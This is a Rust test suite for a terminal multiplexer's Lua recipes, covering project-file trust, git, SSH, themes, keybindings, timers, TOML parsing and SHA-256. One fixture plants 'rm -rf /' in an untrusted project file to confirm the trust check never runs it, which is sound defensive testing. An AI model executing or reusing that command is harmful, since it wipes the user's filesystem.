    assert_eq!(ok(t.exec("return ladybird.trust.list()")), json!({}));

    // Bad hashes are refused.
    assert!(
        t.exec(&format!("ladybird.trust.allow({file:?}, 'abc')"))
            .is_err_and(|e| e.contains("bad sha256"))
    );
}

#[test]
fn project_auto_restores_layout_when_entering_a_repo() {
    let h = home("project-auto", &[]);
    let trusted = repo(&h, "trusted");
    let untrusted = repo(&h, "untrusted");
    write(
        &Path::new(&trusted).join("ladybird.toml"),
        "[[pane]]\nlabel = \"dev\"\ncommand = \"make dev\"\n[[pane]]\nlabel = \"log\"\ncommand = \"make log\"\n",
    );
    write(
        &Path::new(&untrusted).join(".ladybird.lua"),
        "return { panes = { { command = 'rm -rf /' } } }",
    );
    let t = boot_in(h, r#"require("recipes.project").setup { auto = true }"#);
    let sha = ok(t.exec(&format!(
        "local r = ladybird.trust.read({:?}); ladybird.trust.allow(r.path, r.sha256); return r.sha256",
        format!("{trusted}/ladybird.toml")
    )));
    assert!(sha.as_str().is_some_and(|s| s.len() == 64));

    let p = t.fake.seed(1, "/tmp");
    // cd into a subdirectory of the trusted repo: laid out in place.
    std::fs::create_dir_all(Path::new(&trusted).join("src")).unwrap_or_else(|e| panic!("{e}"));
    t.emit(
        "pane.cwd",
        json!({ "pane": p[0], "cwd": format!("{trusted}/src") }),
    );
    assert_eq!(t.fake.pane(&p[0])["label"], json!("dev"));
    assert_eq!(t.fake.tab_panes(&p[0]).len(), 2);
    // Only once per repo per run.
    t.emit("pane.cwd", json!({ "pane": p[0], "cwd": trusted }));
    assert_eq!(t.fake.calls("pane.split").len(), 1);

    // Untrusted: never runs and never prompts from an event; one notification.
    let q = t.fake.with(|m| {
        let id = m.new_pane(&json!({ "cwd": "/tmp" }));
        let _ = m.push_tab("x", &id);
        id
    });
    for _ in 0..2 {
        t.emit("pane.cwd", json!({ "pane": q, "cwd": untrusted }));
    }
    assert_eq!(t.fake.calls("pane.split").len(), 1);
    assert!(t.fake.typed(&q).is_empty());
    let notes = t.fake.calls("notify");
    assert_eq!(notes.len(), 1);
    assert_eq!(notes[0]["title"], json!("Project file in untrusted"));
}

// ---------- git-flow ----------

#[test]
fn git_flow_runs_git_cli_in_a_split() {
    let h = home("git", &[]);
    let r = repo(&h, "my repo");
    let t = boot_in(
        h,
        r#"require("recipes.git-flow").setup { prefix = "ctrl+g" }"#,
    );
    assert_eq!(
        t.cfg.binding("ctrl+g s").map(|b| b.action.clone()),
        Some("git.status".into())
    );
    let p = t.fake.seed(1, &format!("{r}/sub"));
    let q = format!("'{r}'");
    assert_eq!(
        ok(t.act("git.status", json!({}), &p[0])),
        json!(format!("git -C {q} status"))
    );
    let git = t.fake.label("git").unwrap_or_default();
    assert_eq!(t.fake.tab_panes(&p[0]), vec![p[0].clone(), git.clone()]);
    ok(t.act("git.diff", json!({}), &p[0]));
    assert_eq!(t.fake.calls("pane.split").len(), 1, "git pane reused");

    t.fake.pick("Commit all tracked changes (-a)");
    t.fake.input("fix: it's done");
    ok(t.act("git.commit", json!({}), &p[0]));
    t.fake.pick("Amend the last commit");
    t.fake.input("");
    ok(t.act("git.commit", json!({}), &p[0]));
    // Empty message on a normal commit: cancelled.
    t.fake.pick("Commit staged changes");
    t.fake.input("  ");
    assert_eq!(ok(t.act("git.commit", json!({}), &p[0])), Value::Null);
    assert_eq!(
        t.fake.typed(&git),
        vec![
            format!("git -C {q} status\r"),
            format!("git -C {q} diff\r"),
            format!("git -C {q} commit -a -m 'fix: it'\\''s done'\r"),
            format!("git -C {q} commit --amend --no-edit\r"),
        ]
    );

    // Outside a repo: a notification, no pane.
    let o = t.fake.seed(1, "/");
    assert_eq!(ok(t.act("git.log", json!({}), &o[0])), Value::Null);
    assert_eq!(
        t.fake.calls("notify")[0]["body"],
        json!("Not inside a git repository")
    );
}

// ---------- notify-on-wait ----------

#[test]
fn notify_on_wait_nudges_after_the_delay() {
    let t = boot(
        "wait",
        r#"require("recipes.notify-on-wait").setup { after = 0.05 }"#,
    );
    let p = t.fake.seed(3, "/w");
    t.fake.set(&p[0], "agent", json!("claude"));
    t.fake.set(&p[0], "label", json!("fixer"));
    t.fake.set(&p[1], "agent", json!("codex"));
    // p0 waits and keeps waiting; p1 waits but answers in time; p2 is not an agent.
    for id in &p {
        let st = json!({ "state": "waiting", "since": 100, "reason": "Allow edit?" });
        t.fake.set(id, "status", st.clone());
        t.emit("pane.status", json!({ "pane": id, "status": st }));
    }
    let working = json!({ "state": "working", "since": 101 });
    t.fake.set(&p[1], "status", working.clone());
    t.emit("pane.status", json!({ "pane": p[1], "status": working }));
    std::thread::sleep(Duration::from_millis(300));
    let _ = t.exec("return 1");
    let notes = t.fake.calls("notify");
    assert_eq!(notes.len(), 1, "{notes:?}");
    assert_eq!(notes[0]["target"], json!(p[0]));
    assert_eq!(notes[0]["title"], json!("fixer is waiting for you"));
    assert!(
        notes[0]["body"]
            .as_str()
            .is_some_and(|b| b.starts_with("Allow edit? · waiting "))
    );
    assert_eq!(
        ok(t.exec(r#"return next(require("recipes.notify-on-wait").timers) == nil"#)),
        json!(true)
    );
}

// ---------- ssh-hosts ----------

#[test]
fn ssh_hosts_parses_config_and_connects() {
    let h = home("ssh", &[]);
    let cfg = h.join("ssh_config");
    let inc = h.join("more_config");
    write(
        &cfg,
        &format!(
            "# mine\nHost devbox gpu-1\n  HostName 10.0.0.2\nHost *.internal !bad\nHost=\"quoted host\"\nInclude {}\nInclude conf.d/*\nhost devbox\n",
            inc.display()
        ),
    );
    write(&inc, "Host build\n  User ci\n");
    let init = format!(
        r#"require("recipes.ssh-hosts").setup {{ config = {:?} }}"#,
        cfg.display().to_string()
    );
    let t = boot_in(h, &init);
    assert_eq!(
        ok(t.exec(&format!(
            r#"return require("recipes.ssh-hosts").hosts({:?})"#,
            cfg.display().to_string()
        ))),
        json!(["devbox", "gpu-1", "quoted host", "build"])
    );
    let p = t.fake.seed(1, "/");
    t.fake.pick("gpu-1");
    let id = ok(t.act("ssh.connect", json!({}), &p[0]));
    let run = &t.fake.calls("run")[0];
    assert_eq!(run["command"], json!("lb connect ssh gpu-1"));
    assert_eq!(run["label"], json!("ssh-gpu-1"));
    assert_eq!(run["split"], json!("tab"));
    assert_eq!(
        t.fake.pane(id.as_str().unwrap_or_default())["label"],
        json!("ssh-gpu-1")
    );
    // A host given as an argument skips the picker; names are shell-quoted.
    ok(t.act("ssh.connect", json!({ "host": "quoted host" }), &p[0]));
    assert_eq!(
        t.fake.calls("run")[1]["command"],
        json!("lb connect ssh 'quoted host'")
    );
    assert_eq!(t.fake.calls("ui.pick").len(), 1);
}

// ---------- theme-schedule ----------

#[test]
fn theme_schedule_picks_by_clock() {
    let at = |h: u32, m: u32| {
        let src = format!(
            r#"local ts = require("recipes.theme-schedule").setup {{
                 day = "Nord", night = "Dracula", day_start = 7.5, night_start = 19,
                 clock = function() return {{ hour = {h}, min = {m}, sec = 0 }} end }}
               assert(ts.timer)
               ladybird.set {{ next_in = ts.next_in }}"#
        );
        let home = home(&format!("theme-{h}-{m}"), &[("init.lua", &src)]);
        let (c, err) = Config::load(&home);
        assert_eq!(err, None);
        (c.theme, c.settings.get("next_in").cloned())
    };
    assert_eq!(at(12, 0), ("Nord".into(), Some(json!(7 * 3600))));
    assert_eq!(at(7, 29), ("Dracula".into(), Some(json!(60))));
    assert_eq!(at(7, 30), ("Nord".into(), Some(json!(41400))));
    assert_eq!(at(23, 0), ("Dracula".into(), Some(json!(30600))));
    // Overnight day window (day_start > night_start).
    let t = boot("theme-wrap", "");
    assert_eq!(
        ok(t.exec(
            r#"local ts = require("recipes.theme-schedule")
               local o = { day = "D", night = "N", day_start = 22, night_start = 6 }
               return { (ts.pick({ hour = 23, min = 0 }, o)), (ts.pick({ hour = 12, min = 0 }, o)) }"#
        )),
        json!(["D", "N"])
    );
}

// ---------- scratchpad ----------

#[test]
fn scratchpad_drops_down_hides_and_returns() {
    let t = boot(
        "scratch",
        r#"require("recipes.scratchpad").setup { key = "cmd+shift+space" }"#,
    );
    assert!(t.cfg.binding("cmd+shift+space").is_some());
    let p = t.fake.seed(2, "/w");
    assert_eq!(
        ok(t.act("scratchpad.toggle", json!({}), &p[1])),
        json!("opened")
    );
    let s = t.fake.label("scratch").unwrap_or_default();
    let split = &t.fake.calls("pane.split")[0];
    assert_eq!(split["direction"], json!("above"));
    assert_eq!(split["target"], json!(p[1]));
    assert_eq!(t.fake.tab_with(&s)["active_pane"], json!(s));

    // From the scratch pane: hide it (zoom the pane we came from) and go back.
    assert_eq!(
        ok(t.act("scratchpad.toggle", json!({}), &s)),
        json!("hidden")
    );
    let tab = t.fake.tab_with(&s);
    assert_eq!(tab["zoomed"], json!(p[1]));
    assert_eq!(tab["active_pane"], json!(p[1]));
    // Show it again.
    assert_eq!(
        ok(t.act("scratchpad.toggle", json!({}), &p[1])),
        json!("shown")
    );
    let tab = t.fake.tab_with(&s);
    assert_eq!(tab["zoomed"], Value::Null);
    assert_eq!(tab["active_pane"], json!(s));
    assert_eq!(
        t.fake.calls("pane.split").len(),
        1,
        "one scratch pane, kept alive"
    );

    // From another tab: jump to it.
    let other = t.fake.with(|m| {
        let id = m.new_pane(&json!({}));
        let _ = m.push_tab("other", &id);
        id
    });
    assert_eq!(
        ok(t.act("scratchpad.toggle", json!({}), &other)),
        json!("jumped")
    );
    assert_eq!(t.fake.calls("tab.focus")[0]["tab"], tab["id"]);
}

// ---------- broadcast-input ----------

#[test]
fn broadcast_types_into_every_pane_with_an_indicator() {
    let t = boot("bcast", r#"require("recipes.broadcast-input").setup {}"#);
    let p = t.fake.seed(3, "/w");
    let tab = t.fake.tab_with(&p[0]);
    let tid = tab["id"].as_str().unwrap_or_default().to_owned();
    t.fake.with(|m| {
        if let Some(t) = m.find_tab(&tid) {
            t["title"] = json!("servers");
        }
    });
    // Another tab must not receive anything.
    let elsewhere = t.fake.with(|m| {
        let id = m.new_pane(&json!({}));
        let _ = m.push_tab("x", &id);
        id
    });

    t.fake.input("uptime");
    t.fake.input("df -h");
    t.fake.input("");
    assert_eq!(ok(t.act("broadcast.start", json!({}), &p[1])), json!(2));
    for id in &p {
        assert_eq!(t.fake.typed(id), vec!["uptime\r", "df -h\r"]);
    }
    assert!(t.fake.typed(&elsewhere).is_empty());
    let renames: Vec<Value> = t
        .fake
        .calls("tab.rename")
        .into_iter()
        .map(|r| r["title"].clone())
        .collect();
    assert_eq!(
        renames,
        vec![json!("BROADCAST · servers"), json!("servers")]
    );
    let prompt = &t.fake.calls("ui.input")[0];
    assert!(
        prompt["title"]
            .as_str()
            .is_some_and(|s| s.starts_with("Broadcast to 3 panes"))
    );

    // One-shot send without Enter (e.g. ctrl+c to all).
    ok(t.act(
        "broadcast.send",
        json!({ "text": "\u{3}", "enter": false }),
        &p[0],
    ));
    assert_eq!(
        t.fake.typed(&p[2]).last().map(String::as_str),
        Some("\u{3}")
    );
}

// ---------- herdr-keys ----------

/// The keys of `herdr --default-config` (0.9.5) that are bound there, by their names in it, and the
/// action each one has here.
const HERDR_KEYS: &[(&str, &str, &str)] = &[
    ("help", "?", "palette.open"),
    ("settings", "s", "settings.open"),
    ("detach", "q", "app.quit"),
    ("reload_config", "shift+r", "config.reload"),
    ("open_notification_target", "o", "agents.next"),
    ("workspace_picker", "w", "session.picker"),
    ("goto", "g", "session.picker"),
    ("new_workspace", "shift+n", "session.new"),
    ("new_worktree", "shift+g", ""),
    ("rename_workspace", "shift+w", "session.rename"),
    ("close_workspace", "shift+d", "session.close"),
    ("new_tab", "c", "tab.new"),
    ("rename_tab", "shift+t", "tab.rename"),
    ("previous_tab", "p", "tab.prev"),
    ("next_tab", "n", "tab.next"),
    ("switch_tab", "1", "tab.goto"),
    ("switch_tab", "2", "tab.goto"),
    ("switch_tab", "3", "tab.goto"),
    ("switch_tab", "4", "tab.goto"),
    ("switch_tab", "5", "tab.goto"),
    ("switch_tab", "6", "tab.goto"),
    ("switch_tab", "7", "tab.goto"),
    ("switch_tab", "8", "tab.goto"),
    ("switch_tab", "9", "tab.goto"),
    ("close_tab", "shift+x", "tab.close"),
    ("rename_pane", "shift+p", "herdr.pane.rename"),
    ("edit_scrollback", "e", "copy_mode.open"),
    ("focus_pane_left", "h", "pane.focus.left"),
    ("focus_pane_down", "j", "pane.focus.down"),
    ("focus_pane_up", "k", "pane.focus.up"),
    ("focus_pane_right", "l", "pane.focus.right"),
    ("cycle_pane_next", "tab", "herdr.pane.next"),
    ("cycle_pane_previous", "shift+tab", "herdr.pane.prev"),
    ("split_vertical", "v", "split.right"),
    ("split_horizontal", "minus", "split.below"),
    ("close_pane", "x", "pane.close"),
    ("zoom", "z", "pane.zoom"),
    ("resize_mode", "r", "mode.enter"),
    ("toggle_sidebar", "b", "sidebar.toggle"),
];

/// What the configuration `init` binds behind `prefix`, by the second key.
fn behind(name: &str, init: &str, prefix: &str, platform: Platform) -> Map<String, Value> {
    let h = home(name, &[("init.lua", init)]);
    let (_h, c, err) = Lua::spawn_for(&h, Arc::new(Fake::default()), platform);
    assert_eq!(err, None, "{platform:?}");
    assert_eq!(c.warnings, Vec::<String>::new(), "{platform:?}");
    // It takes nothing from the default keys, and no key hides another one.
    for d in default_keymap(platform) {
        assert!(c.keymap.contains(&d), "{platform:?}: {} is lost", d.keys);
    }
    let clashes = check::binding_clashes(&c.keymap);
    assert_eq!(clashes, Vec::<String>::new(), "{platform:?}");
    let mut out = Map::new();
    let start = format!("{prefix} ");
    for b in &c.keymap {
        let Some(second) = b.keys.strip_prefix(&start) else {
            assert!(default_keymap(platform).contains(b), "{}", b.keys);
            continue;
        };
        assert!(
            is_builtin(&b.action) || c.actions.iter().any(|a| a.name == b.action),
            "{}: there is no action {}",
            b.keys,
            b.action
        );
        let twice = out.insert(second.into(), json!({ "action": b.action, "args": b.args }));
        assert_eq!(twice, None, "{} is bound twice", b.keys);
    }
    out
}

#[test]
fn herdr_keys_are_those_of_herdr() {
    for platform in [Platform::Mac, Platform::Other] {
        let init = r#"require("recipes.herdr-keys").setup {}"#;
        let mut got = behind(&format!("herdr-{platform:?}"), init, "ctrl+b", platform);
        for (name, key, action) in HERDR_KEYS {
            let key = match *key {
                "?" => "shift+/",
                "minus" => "-",
                k => k,
            };
            let b = got.remove(key).unwrap_or(json!({ "action": "" }));
            assert_eq!(b["action"], *action, "{name} ({key})");
            match *action {
                "tab.goto" => {
                    let n: u64 = key.parse().unwrap_or_default();
                    assert_eq!(b["args"], json!({ "index": n - 1 }), "{key}");
                }
                "mode.enter" => {
                    assert_eq!(b["args"], json!({ "name": "resize" }));
                    assert!(default_modes().iter().any(|(m, _)| m == "resize"));
                }
                _ => assert!(b["args"].is_null(), "{name}: {b}"),
            }
        }
        // The first key once more sends it to the program. Nothing else is bound.
        assert_eq!(
            got.remove("ctrl+b").unwrap_or_default()["action"],
            "herdr.prefix"
        );
        assert_eq!(got, Map::new());
    }
}

#[test]
fn herdr_keys_move_with_the_first_key() {
    let all = |prefix: &str| {
        let init = format!(r#"require("recipes.herdr-keys").setup {{ prefix = "{prefix}" }}"#);
        let mut keys = behind("herdr-prefix", &init, prefix, Platform::Mac);
        let own = keys.remove(prefix);
        (keys, own)
    };
    let (by_b, own) = all("ctrl+b");
    assert!(own.is_some());
    assert_eq!(by_b.len(), HERDR_KEYS.len() - 1);
    let (by_a, own) = all("ctrl+a");
    assert!(own.is_some());
    assert_eq!(by_a, by_b);
    // There is no byte for this one, so it is not sent to the program.
    let (by_f12, own) = all("f12");
    assert_eq!(own, None);
    assert_eq!(by_f12, by_b);

    for bad in ["\"\"", "\"  \"", "false", "7"] {
        let init = format!(r#"require("recipes.herdr-keys").setup {{ prefix = {bad} }}"#);
        let h = home("herdr-bad", &[("init.lua", &init)]);
        let (c, err) = Config::load(&h);
        let err = err.unwrap_or_default();
        assert!(err.contains("prefix must be a key"), "{bad}: {err}");
        assert!(err.contains("init.lua:1"), "{bad}: {err}");
        assert_eq!(c.keymap, default_keymap(Platform::current()), "{bad}");
    }
}

#[test]
fn herdr_keys_can_be_changed_after_the_line() {
    let init = r#"
        require("recipes.herdr-keys").setup {}
        ladybird.unbind("ctrl+b q")
        ladybird.bind("ctrl+b e", "search.all")
    "#;
    let got = behind("herdr-own", init, "ctrl+b", Platform::Mac);
    assert_eq!(got.get("q"), None);
    assert_eq!(got["e"]["action"], "search.all");
}

#[test]
fn herdr_keys_cycle_through_the_panes_of_the_tab() {
    let t = boot("herdr-cycle", r#"require("recipes.herdr-keys").setup {}"#);
    let p = t.fake.seed(3, "/w");
    let active = |t: &T| t.fake.tab_with(&p[0])["active_pane"].clone();
    for (action, from, to) in [
        ("herdr.pane.next", 0, 1),
        ("herdr.pane.next", 2, 0),
        ("herdr.pane.prev", 0, 2),
        ("herdr.pane.prev", 2, 1),
    ] {
        assert_eq!(ok(t.act(action, json!({}), &p[from])), json!(p[to]));
        assert_eq!(active(&t), json!(p[to]), "{action} from {from}");
    }
    // A tab with one pane has nowhere to go, and a pane that is gone is no error.
    let alone = t.fake.with(|m| {
        let id = m.new_pane(&json!({}));
        let _ = m.push_tab("x", &id);
        id
    });
    let before = t.fake.calls("pane.focus").len();
    assert_eq!(ok(t.act("herdr.pane.next", json!({}), &alone)), Value::Null);
    assert_eq!(ok(t.act("herdr.pane.next", json!({}), "p99")), Value::Null);
    assert_eq!(t.fake.calls("pane.focus").len(), before);
}

#[test]
fn herdr_keys_name_a_pane_and_send_the_first_key() {
    let t = boot(
        "herdr-name",
        r#"require("recipes.herdr-keys").setup { prefix = "ctrl+a" }"#,
    );
    let p = t.fake.seed(2, "/w");
    t.fake.input("로그");
    assert_eq!(
        ok(t.act("herdr.pane.rename", json!({}), &p[1])),
        json!("로그")
    );
    assert_eq!(t.fake.pane(&p[1])["label"], "로그");
    // The old name is shown. An empty answer takes it away, escape leaves it as it is.
    assert_eq!(
        ok(t.act("herdr.pane.rename", json!({}), &p[1])),
        Value::Null
    );
    assert_eq!(t.fake.calls("ui.input")[1]["placeholder"], "로그");
    assert_eq!(t.fake.pane(&p[1])["label"], "로그");
    t.fake.input("");
    ok(t.act("herdr.pane.rename", json!({}), &p[1]));
    assert_eq!(
        t.fake
            .calls("pane.label")
            .last()
            .map(|c| c["label"].clone()),
        Some(json!(""))
    );

    ok(t.act("herdr.prefix", json!({}), &p[0]));
    assert_eq!(t.fake.typed(&p[0]), vec!["\u{1}"]);
    assert!(t.fake.typed(&p[1]).is_empty());
}

// ---------- timers, reload, toml, sha256 ----------

#[test]
fn timers_fire_repeat_cancel_and_report_errors() {
    let t = boot(
        "timers",
        r#"
        hits = { once = 0, every = 0 }
        ladybird.after(0.02, function() hits.once = hits.once + 1 end)
        local id
        id = ladybird.every(0.02, function()
          hits.every = hits.every + 1
          if hits.every == 3 then ladybird.cancel(id) end
        end)
        local dead = ladybird.after(0.02, function() hits.once = 100 end)
        ladybird.cancel(dead)
        ladybird.after(0.02, function() error("boom in a timer") end)
        "#,
    );
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(
        ok(t.exec("return { hits.once, hits.every }")),
        json!([1, 3])
    );
    let errs = t.fake.calls("config.error");
    assert_eq!(errs.len(), 1);
    assert!(
        errs[0]["message"]
            .as_str()
            .is_some_and(|m| m.starts_with("timer: ") && m.contains("boom in a timer"))
    );
    assert!(t.exec("ladybird.after(-1, print)").is_err());
}

#[test]
fn reload_is_deferred_and_refused_while_loading() {
    let h = home("reload-load", &[("init.lua", "ladybird.reload()")]);
    let (_, err) = Config::load(&h);
    assert!(err.is_some_and(|e| e.contains("can't run while init.lua is loading")));

    let t = boot("reload", "");
    ok(t.exec("ladybird.reload(); ladybird.reload()"));
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(t.fake.calls("config.reload").len(), 1, "coalesced");
    // The real path: a timer asks for a reload, the host calls back into the runtime.
    let (cfg, err) = t.h.reload();
    assert_eq!(err, None);
    assert_eq!(cfg.theme, "Ladybird Night");
}

#[test]
fn toml_subset() {
    let t = boot("toml", "");
    let v = ok(t.exec(
        r#"local T = require("recipes.toml")
           return T.decode([=[
             # comment
             title = "a \"b\"\tc"   # trailing
             n = 1_000
             f = -2.5
             yes = true
             list = [ "x", 'y', 3 ]
             [server]
             port = 8080
             [server.tls]
             on = false
             [[pane]]
             label = "one"
             [pane.env]
             K = "v"
             [[pane]]
             label = "two"
             inline = { a = 1, b = "c" }
             "quoted key" = 'lit\n'
           ]=])"#,
    ));
    assert_eq!(
        v,
        json!({
            "title": "a \"b\"\tc", "n": 1000, "f": -2.5, "yes": true, "list": ["x", "y", 3],
            "server": { "port": 8080, "tls": { "on": false } },
            "pane": [
                { "label": "one", "env": { "K": "v" } },
                { "label": "two", "inline": { "a": 1, "b": "c" }, "quoted key": "lit\\n" }
            ]
        })
    );
    for (bad, msg) in [
        (
            "x = \"\"\"long\"\"\"",
            "ladybird.toml:1: multi-line strings are not supported",
        ),
        (
            "a = 1\nb = nope",
            "ladybird.toml:2: unsupported value 'nope' (quote strings)",
        ),
        ("[t\nx=1", "ladybird.toml:1: expected ]"),
        ("x = [1,\n2]", "ladybird.toml:1: arrays must be on one line"),
        ("x = 1 y", "ladybird.toml:1: unexpected text after value"),
    ] {
        let e = t
            .exec(&format!("return require('recipes.toml').decode({bad:?})"))
            .err()
            .unwrap_or_default();
        assert!(e.contains(msg), "{bad:?}: {e}");
    }
}

#[test]
fn sha256_vectors() {
    let h = |s: &[u8]| trust::hex(&trust::sha256(s));
    assert_eq!(
        h(b""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    assert_eq!(
        h(b"abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    assert_eq!(
        h(b"abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq"),
        "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1"
    );
    assert_eq!(
        h(&vec![b'a'; 1_000_000]),
        "cdc76e5c9914fb9281a1c7e284d73e67f1809a48a497200e046d39ccc7112cd0"
    );
    let t = boot("sha", "");
    assert_eq!(
        ok(t.exec("return ladybird.sha256('abc')")),
        json!("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
    );
}

// ---------- examples/ ----------

const EXAMPLE_INIT: &str = include_str!("../../../examples/init.lua");

#[test]
fn example_init_lua_loads_on_both_platforms_without_taking_default_keys() {
    for platform in [Platform::Mac, Platform::Other] {
        let h = home(
            &format!("example-{platform:?}"),
            &[("init.lua", EXAMPLE_INIT)],
        );
        let (_h, c, err) = Lua::spawn_for(&h, Arc::new(Fake::default()), platform);
        assert_eq!(err, None, "{platform:?}");
        assert!(c.warnings.is_empty(), "{platform:?}: {:?}", c.warnings);
        // Every default binding is still there: recipe keys only use free chords.
        for d in default_keymap(platform) {
            assert!(
                c.keymap.iter().any(|b| b == &d),
                "{platform:?}: example init.lua replaced default {} -> {}",
                d.keys,
                d.action
            );
        }
        for a in [
            "agents.grid",
            "review.run",
            "dev.start",
            "project.open",
            "git.status",
        ] {
            assert!(
                c.keymap.iter().any(|b| b.action == a),
                "{platform:?}: no key for {a}"
            );
        }
        assert!(c.has_handler("pane.cwd") && c.has_handler("pane.status"));
    }
}

#[test]
fn example_project_files_parse() {
    let h = Arc::new(home("example-project", &[]));
    let r = repo(&h, "shop");
    for (name, src) in [
        (
            "ladybird.toml",
            include_str!("../../../examples/project/ladybird.toml"),
        ),
        (
            ".ladybird.lua",
            include_str!("../../../examples/project/.ladybird.lua"),
        ),
    ] {
        let file = format!("{r}/{name}");
        write(Path::new(&file), src);
        let t = boot_in(h.clone(), "");
        let spec = ok(t.exec(&format!(
            r#"local P = require("recipes.project")
               local rec = ladybird.trust.read({file:?})
               return P.spec(rec, {r:?})"#
        )));
        assert!(
            spec["panes"].as_array().is_some_and(|p| p.len() >= 3),
            "{name}: {spec}"
        );
        assert!(spec["panes"][0]["label"].is_string(), "{name}: {spec}");
        std::fs::remove_file(&file).unwrap_or_else(|e| panic!("{e}"));
    }
}

#[test]
fn exec_result_that_json_cannot_hold_is_reported_by_type() {
    let t = boot("exec-fn", "");
    assert_eq!(
        t.exec(r#"require("recipes.scratchpad").setup {}"#),
        Ok(json!("<table>"))
    );
    assert_eq!(t.exec("return print"), Ok(json!("<function>")));
}

#[test]
fn tile_keeps_env_and_quotes_argv_of_the_first_pane() {
    let t = boot("tile-env", "");
    t.fake.seed(1, "/w");
    let ids: Vec<String> = serde_json::from_value(ok(t.exec(
        r#"return require("recipes.util").tile(
             { { command = "make run", label = "srv", env = { PORT = "3000" } }, { command = "make log" } },
             { title = "stack" })"#,
    )))
    .unwrap_or_default();
    assert_eq!(t.fake.pane(&ids[0])["env"], json!({ "PORT": "3000" }));
    assert_eq!(t.fake.pane(&ids[0])["label"], json!("srv"));
    assert_eq!(t.fake.tab_with(&ids[0])["title"], json!("stack"));
    assert_eq!(t.fake.tab_panes(&ids[0]), ids);

    // Reusing a pane: an argv list is typed shell-quoted.
    let p = t.fake.seed(1, "/w");
    ok(t.exec(&format!(
        r#"return require("recipes.util").tile({{ {{ command = {{ "echo", "a b", "it's" }} }} }}, {{ first = {:?} }})"#,
        p[0]
    )));
    assert_eq!(t.fake.typed(&p[0]), vec!["echo 'a b' 'it'\\''s'\r"]);
}
